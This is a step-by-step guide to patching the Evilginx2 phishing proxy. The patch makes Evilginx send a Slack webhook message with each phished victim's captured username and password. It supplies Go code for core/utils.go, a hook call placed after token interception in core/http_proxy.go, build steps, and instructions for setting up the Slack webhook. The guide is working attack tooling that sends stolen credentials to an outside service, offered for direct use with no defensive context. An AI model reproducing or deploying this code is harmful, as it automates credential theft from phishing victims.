# Evilginx & Slack Integration

Get Slack notification (Captured username and password) for each successfully session captured from [Evilginx](https://github.com/kgretzky/evilginx2.git).

## Download Evilginx source code

```bash
git clone --depth 1 https://github.com/kgretzky/evilginx2.git
```

## Edit imports

Add the following packages to the imports in `core\utils.go`

```go
"github.com/anthonycorbacho/slack-webhook"
"github.com/kgretzky/evilginx2/log"
```

![image.png](pics/image.png)

## Adding packages

Run the following commands, in the root `Evilginx` cloned directory to add the new packages

```go
go mod tidy
go mod vendor
```

## Create the hook function

Copy the following function to `core\utils.go`

```go
func SlackHook(s string) {
	var slack_url string = os.Getenv("SLACK_URL")

	// If env set but value lt 2, then it probably not a url
	// If env not set the len will be 0
	if len(slack_url) < 2 {
		log.Debug("No SLACK_URL configured")
		return
	}

	msg := slack.Message{
		Text: s,
	}

	err := slack.Send(slack_url, msg)

	if err != nil {
		log.Error("SlackHook: %v", err)
		return
	}
	log.Info("SlackHook sent")

}
```
Should looks like this:

![image.png](pics/image%201.png)

## Trigger hook on successful captured session

Edit `core\http_proxy.go` right after the following line

```go
log.Success("[%d] all authorization tokens intercepted!", ps.Index)
```

And add the hook function

```go
SlackHook(fmt.Sprintf("Phished user: User: %s, Password: %s", s.Username, s.Password))
```

![image.png](pics/image%202.png)

## Optional - Test integration

If you want to make sure that the integration works properly, you can add another call to the function in `main.go` right before the end of the file. This will send a slack message every time you'll start Evilginx.

(This function will be fired only if you run Evilginx in debug mode `evilginx -debug` )

```go
if *debug_log {
		core.SlackHook("Evilginx integration works")
	}
```

![image.png](pics/image%203.png)

## Build Evilginx

As simple as `go build` in the root directory

## Create Slack Application

> **_NOTE:_** If you already have an application, go to [`https://api.slack.com/apps`](https://api.slack.com/apps) and choose one of your apps, then skip to [here](#new-webhook).


### Create App
Create a new Slack application [https://api.slack.com/apps/new](https://api.slack.com/apps/new) and choose `From scratch` 

![image.png](pics/image%204.png)

### App Name and Workspace
Choose an app name and the `workspace`, then click `Create App`

![image.png](pics/image%205.png)

### New Webhook
1. Go to `Incoming Webhooks` from the left side menu, and toggle the button to `On` and click `Add New Webhook to Workspace` 

![image.png](pics/image%206.png)

2. Choose to whom the message will be sent and click `Allow`

![image.png](pics/image%207.png)

3. Copy the newly generated `Webhook URL` for the next stage (You can test that everything works properly with the Sample curl command provided above the URL) 

![image.png](pics/image%208.png)

## Final Step

Now all you need to do is to populate an environment variable called `SLACK_URL` with your Webhook endpoint:
- Linux `export SLACK_URL="YOUR ENDPOINT"`
- Windows CMD `set SLACK_URL="YOUR ENDPOINT"`
- Windows PowerShell `$Env:SLACK_URL="YOUR ENDPOINT"`

**Make sure to run Evilginx from the same window that you’ve set the environment variable**